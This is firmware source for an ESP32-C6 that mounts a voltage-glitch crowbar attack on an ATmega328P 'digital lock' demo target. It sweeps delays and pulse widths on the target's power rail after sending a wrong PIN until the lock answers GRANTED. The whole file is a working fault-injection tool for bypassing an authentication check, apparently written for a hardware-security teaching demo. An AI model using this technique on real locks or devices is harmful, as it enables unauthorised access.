// ESP32-C6 crowbar attacker — demo "rómpelo"
// -----------------------------------------------------------------------------
// This firmware turns an ESP32-C6-DevKitC-1 into a self-contained crowbar
// attacker for a small ATmega328P "digital lock" target.
//
// It sends a wrong PIN over UART, waits for the target's PD7 trigger to go
// high, waits a programmable delay, fires a low-side crowbar MOSFET on the
// target's 3.3 V rail, then reads DENIED / GRANTED from the target.
//
// Wiring, pin map, safety limits and the bring-up procedure live in
// docs/demo-romperlo/ESP32-C6-DEMO.md. Read that before powering anything.
//
// HARD RULE: the crowbar drain goes to the TARGET rail only. Never to the C6
// 3V3 pin, the USB 5V, or the FaultyCat rail.

#include <Arduino.h>
#include <esp_task_wdt.h>

// ----------------------------- pin map ---------------------------------------
// All pins below are safe on the ESP32-C6-DevKitC-1 (not strapping pins).
static constexpr uint8_t PIN_LED_RED    = 0;
static constexpr uint8_t PIN_LED_YELLOW = 1;
static constexpr uint8_t PIN_LED_GREEN  = 2;
static constexpr uint8_t PIN_LED_BLUE   = 3;

static constexpr uint8_t PIN_CROWBAR    = 6;   // gate MOSFET through 220 ohm
static constexpr uint8_t PIN_TRIGGER    = 7;   // target PD7, active high
static constexpr uint8_t PIN_TGT_TX     = 10;  // C6 TX -> target PD0 (RX)
static constexpr uint8_t PIN_TGT_RX     = 11;  // C6 RX <- target PD1 (TX)
static constexpr uint8_t PIN_TGT_RESET  = 18;  // target RESET, active low
static constexpr uint8_t PIN_BUTTON     = 19;  // start/stop, to GND

// ----------------------------- limits ----------------------------------------
static constexpr uint32_t TARGET_BAUD        = 9600;
static constexpr uint32_t MAX_WIDTH_US        = 20;    // hard ceiling
static constexpr uint32_t MIN_WIDTH_US        = 1;
static constexpr uint32_t MIN_PERIOD_MS       = 10;    // between pulses
static constexpr uint32_t TRIGGER_TIMEOUT_US  = 20000; // target auth window
static constexpr uint32_t RESPONSE_TIMEOUT_MS = 50;
static constexpr uint8_t  MAX_CONSECUTIVE_FAILS = 10;

// ----------------------------- state -----------------------------------------
HardwareSerial TargetSerial(1);

struct Config {
  uint32_t window_us = 10000;
  uint32_t step_us   = 2;
  uint32_t widths[5] = {1, 2, 4, 8, 16};
  uint8_t  n_widths  = 5;
  uint32_t response_ms = RESPONSE_TIMEOUT_MS;
};
static Config cfg;

static bool     g_running = false;
static bool     g_stop    = false;
static bool     g_error   = false;
static uint32_t g_attempt = 0;
static uint32_t g_denied  = 0;
static uint32_t g_granted = 0;
static uint32_t g_timeout = 0;
static uint32_t g_reset   = 0;
static uint32_t g_no_trig = 0;

enum Result : uint8_t {
  R_DENIED,
  R_GRANTED,
  R_TIMEOUT,
  R_NO_TRIGGER,
  R_RESET,
  R_ERROR,
};

static const char *resultName(Result r) {
  switch (r) {
    case R_DENIED:     return "DENIED";
    case R_GRANTED:    return "GRANTED";
    case R_TIMEOUT:    return "TIMEOUT";
    case R_NO_TRIGGER: return "NO_TRIGGER";
    case R_RESET:      return "RESET";
    case R_ERROR:      return "ERROR";
  }
  return "?";
}

// ----------------------------- LEDs ------------------------------------------
static void leds(bool r, bool y, bool g, bool b) {
  digitalWrite(PIN_LED_RED, r ? HIGH : LOW);
  digitalWrite(PIN_LED_YELLOW, y ? HIGH : LOW);
  digitalWrite(PIN_LED_GREEN, g ? HIGH : LOW);
  digitalWrite(PIN_LED_BLUE, b ? HIGH : LOW);
}
static void ledIdle()    { leds(true, false, false, true); }
static void ledAttack()  { leds(true, true, false, false); }
static void ledSuccess() { leds(false, false, true, false); }
static void ledError()   { leds(true, false, false, false); }

// ----------------------------- helpers ---------------------------------------
static String readLine(uint32_t timeout_ms) {
  String s;
  uint32_t t0 = millis();
  while (millis() - t0 < timeout_ms) {
    while (TargetSerial.available()) {
      char c = (char)TargetSerial.read();
      if (c == '\n') return s;
      if (c != '\r' && s.length() < 64) s += c;
    }
    yield();
  }
  return s;
}

static bool waitReady(uint32_t timeout_ms) {
  uint32_t t0 = millis();
  while (millis() - t0 < timeout_ms) {
    if (TargetSerial.available()) {
      String s = readLine(20);
      if (s == "READY") return true;
    }
    yield();
  }
  return false;
}

static void resetTarget() {
  // The C6 GPIO is 3.3 V; the target RESET has a 10k pull-up to 3.3 V.
  digitalWrite(PIN_TGT_RESET, LOW);
  delay(5);
  digitalWrite(PIN_TGT_RESET, HIGH);
  delay(100);
  while (TargetSerial.available()) TargetSerial.read();
}

static void firePulse(uint32_t width_us) {
  if (width_us < MIN_WIDTH_US) width_us = MIN_WIDTH_US;
  if (width_us > MAX_WIDTH_US) width_us = MAX_WIDTH_US;
  // Keep the pulse deterministic: no USB/serial ISR stretching it.
  noInterrupts();
  digitalWrite(PIN_CROWBAR, HIGH);
  delayMicroseconds(width_us);
  digitalWrite(PIN_CROWBAR, LOW);
  interrupts();
}

// Send a wrong PIN. The target replies DENIED unless the glitch flips g_ok.
static Result attempt(uint32_t delay_us, uint32_t width_us) {
  while (TargetSerial.available()) TargetSerial.read();

  TargetSerial.print("P0000\n");

  // 1) Wait for the target to enter its auth check.
  uint32_t t0 = micros();
  while (digitalRead(PIN_TRIGGER) == LOW) {
    if (micros() - t0 > TRIGGER_TIMEOUT_US) return R_NO_TRIGGER;
    yield();
  }

  // 2) Wait the configured delay, then crowbar the target rail.
  if (delay_us) delayMicroseconds(delay_us);
  firePulse(width_us);

  // 3) The target lowers PD7 when the check finishes. If it reset, PD7
  //    floats low (external 10k pulldown) and we fall through.
  t0 = micros();
  while (digitalRead(PIN_TRIGGER) == HIGH) {
    if (micros() - t0 > TRIGGER_TIMEOUT_US) break;
    yield();
  }

  // 4) Classify the response.
  String resp = readLine(cfg.response_ms);
  if (resp == "GRANTED") return R_GRANTED;
  if (resp == "DENIED")  return R_DENIED;
  if (resp == "READY")   return R_RESET;
  if (resp.length() == 0) return R_TIMEOUT;
  return R_RESET;  // garbage after a reset / partial line
}

static bool stopRequested() {
  if (digitalRead(PIN_BUTTON) == LOW) {
    delay(30);
    if (digitalRead(PIN_BUTTON) == LOW) {
      while (digitalRead(PIN_BUTTON) == LOW) delay(10);
      return true;
    }
  }
  if (Serial.available() && Serial.peek() == 'x') {
    Serial.read();
    return true;
  }
  return false;
}

static void logResult(uint32_t d, uint32_t w, Result r) {
  Serial.printf("{\"n\":%lu,\"d\":%lu,\"w\":%lu,\"r\":\"%s\"}\n",
                (unsigned long)g_attempt, (unsigned long)d,
                (unsigned long)w, resultName(r));
}

// ----------------------------- campaign --------------------------------------
static void runCampaign() {
  g_running = true;
  g_stop = false;
  g_error = false;
  g_attempt = 0;
  g_denied = g_granted = g_timeout = g_reset = g_no_trig = 0;

  Serial.println("CAMPAIGN START");
  ledAttack();

  uint8_t consecutive_fails = 0;
  uint32_t last_pulse_ms = 0;

  for (uint8_t wi = 0; wi < cfg.n_widths && !g_stop; wi++) {
    uint32_t w = cfg.widths[wi];
    for (uint32_t d = 0; d <= cfg.window_us && !g_stop; d += cfg.step_us) {
      if (stopRequested()) { g_stop = true; break; }

      // Enforce a minimum period between crowbar pulses.
      uint32_t now = millis();
      if (last_pulse_ms && (now - last_pulse_ms) < MIN_PERIOD_MS) {
        delay(MIN_PERIOD_MS - (now - last_pulse_ms));
      }
      last_pulse_ms = millis();

      Result r = attempt(d, w);
      g_attempt++;
      logResult(d, w, r);

      switch (r) {
        case R_GRANTED:
          g_granted++;
          g_running = false;
          ledSuccess();
          Serial.printf("SUCCESS d=%lu w=%lu\n",
                        (unsigned long)d, (unsigned long)w);
          return;

        case R_DENIED:
          g_denied++;
          consecutive_fails = 0;
          break;

        case R_TIMEOUT:
          g_timeout++;
          consecutive_fails++;
          break;

        case R_NO_TRIGGER:
          g_no_trig++;
          consecutive_fails++;
          break;

        case R_RESET:
        case R_ERROR:
        default:
          g_reset++;
          consecutive_fails++;
          break;
      }

      if (consecutive_fails >= MAX_CONSECUTIVE_FAILS) {
        g_error = true;
        g_running = false;
        ledError();
        Serial.println("ERROR: target not responding (check power/reset/UART)");
        return;
      }

      // If the target reset or hung, put it back in a known state.
      if (r == R_TIMEOUT || r == R_RESET || r == R_NO_TRIGGER) {
        resetTarget();
        waitReady(500);
      }

      // Yellow "working" flicker, one toggle per attempt.
      digitalWrite(PIN_LED_YELLOW, (g_attempt & 1) ? HIGH : LOW);
      delay(1);
    }
  }

  g_running = false;
  ledIdle();
  Serial.println(g_stop ? "CAMPAIGN STOPPED" : "CAMPAIGN DONE");
}

// ----------------------------- console ---------------------------------------
static void printStatus() {
  Serial.printf("attempts=%lu denied=%lu granted=%lu timeout=%lu reset=%lu no_trig=%lu\n",
                (unsigned long)g_attempt, (unsigned long)g_denied,
                (unsigned long)g_granted, (unsigned long)g_timeout,
                (unsigned long)g_reset, (unsigned long)g_no_trig);
  Serial.printf("window_us=%lu step_us=%lu widths=%lu,%lu,%lu,%lu,%lu\n",
                (unsigned long)cfg.window_us, (unsigned long)cfg.step_us,
                (unsigned long)cfg.widths[0], (unsigned long)cfg.widths[1],
                (unsigned long)cfg.widths[2], (unsigned long)cfg.widths[3],
                (unsigned long)cfg.widths[4]);
}

static void printHelp() {
  Serial.println("commands:");
  Serial.println("  s                    start campaign");
  Serial.println("  x                    stop campaign");
  Serial.println("  r                    reset target + wait READY");
  Serial.println("  p <delay_us> <width_us>  single attempt with P0000");
  Serial.println("  g <width_us>         manual pulse, DUMMY LOAD ONLY");
  Serial.println("  w <window_us> <step_us>  configure sweep");
  Serial.println("  c                    status");
  Serial.println("  ?                    this help");
}

static void handleCommand(String &line) {
  if (line == "s") {
    runCampaign();
  } else if (line == "x") {
    g_stop = true;
    Serial.println("STOP REQUESTED");
  } else if (line == "r") {
    resetTarget();
    Serial.println(waitReady(1000) ? "TARGET READY" : "TARGET NOT READY");
  } else if (line == "c") {
    printStatus();
  } else if (line == "?") {
    printHelp();
  } else if (line == "g") {
    Serial.println("ERR: g needs <width_us> (dummy load only)");
  } else if (line.startsWith("g ")) {
    unsigned long w = 0;
    if (sscanf(line.c_str(), "g %lu", &w) == 1) {
      Serial.println("WARNING: manual pulse — dummy load only");
      firePulse((uint32_t)w);
      Serial.printf("PULSE %lu us\n", w);
    } else {
      Serial.println("ERR: g <width_us>");
    }
  } else if (line.startsWith("p ")) {
    unsigned long d = 0, w = 0;
    if (sscanf(line.c_str(), "p %lu %lu", &d, &w) == 2) {
      g_attempt++;
      Result r = attempt((uint32_t)d, (uint32_t)w);
      logResult((uint32_t)d, (uint32_t)w, r);
      if (r == R_GRANTED) { ledSuccess(); g_granted++; }
      else if (r == R_TIMEOUT || r == R_RESET || r == R_NO_TRIGGER) {
        resetTarget(); waitReady(500); ledIdle();
      } else ledIdle();
    } else {
      Serial.println("ERR: p <delay_us> <width_us>");
    }
  } else if (line.startsWith("w ")) {
    unsigned long win = 0, step = 0;
    if (sscanf(line.c_str(), "w %lu %lu", &win, &step) == 2 && win > 0 && step > 0) {
      cfg.window_us = (uint32_t)win;
      cfg.step_us = (uint32_t)step;
      Serial.printf("window_us=%lu step_us=%lu\n", win, step);
    } else {
      Serial.println("ERR: w <window_us> <step_us>");
    }
  } else {
    Serial.println("ERR: unknown command; ? for help");
  }
}

// ----------------------------- Arduino ---------------------------------------
void setup() {
  // Crowbar OFF first: the external 10k pulldown is the second safety.
  pinMode(PIN_CROWBAR, OUTPUT);
  digitalWrite(PIN_CROWBAR, LOW);

  pinMode(PIN_LED_RED, OUTPUT);
  pinMode(PIN_LED_YELLOW, OUTPUT);
  pinMode(PIN_LED_GREEN, OUTPUT);
  pinMode(PIN_LED_BLUE, OUTPUT);
  ledIdle();

  pinMode(PIN_TRIGGER, INPUT_PULLDOWN);
  pinMode(PIN_BUTTON, INPUT_PULLUP);

  pinMode(PIN_TGT_RESET, OUTPUT);
  digitalWrite(PIN_TGT_RESET, HIGH);

  Serial.begin(115200);
  delay(200);
  Serial.println();
  Serial.println("C6 crowbar attacker v0.1");
  Serial.println("type ? for help");

  TargetSerial.begin(TARGET_BAUD, SERIAL_8N1, PIN_TGT_RX, PIN_TGT_TX);
  esp_task_wdt_deinit();

  resetTarget();
  Serial.println(waitReady(1000) ? "TARGET READY" : "TARGET NOT READY");
}

void loop() {
  static bool lastButton = false;
  bool pressed = (digitalRead(PIN_BUTTON) == LOW);
  if (pressed && !lastButton && !g_running) {
    runCampaign();
    lastButton = true;  // avoid auto-restart if the button is still held
  } else {
    lastButton = pressed;
  }

  if (Serial.available()) {
    String line = Serial.readStringUntil('\n');
    line.trim();
    if (line.length()) handleCommand(line);
  }

  if (g_error) {
    static uint32_t lastBlink = 0;
    if (millis() - lastBlink > 250) {
      lastBlink = millis();
      digitalWrite(PIN_LED_RED, !digitalRead(PIN_LED_RED));
    }
  }

  delay(5);
}
